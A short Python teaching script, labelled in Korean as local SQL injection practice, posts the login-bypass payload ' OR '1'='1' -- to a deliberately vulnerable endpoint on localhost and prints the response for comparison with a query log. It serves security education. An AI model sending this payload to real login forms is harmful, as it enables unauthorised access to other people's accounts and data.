import requests

BASE = "http://127.0.0.1:5000"
payload = {
    "username": "' OR '1'='1' -- ",
    "password": "anything"
}

r = requests.post(f"{BASE}/login/vulnerable", data=payload)
print("[취약한 로그인 - 로컬 학습용 SQL Injection 입력]")
print("상태 코드:", r.status_code)
print("응답 길이:", len(r.text))
print("브라우저에서 /query-log 를 열어 실행된 SQL 문장을 비교하세요.")
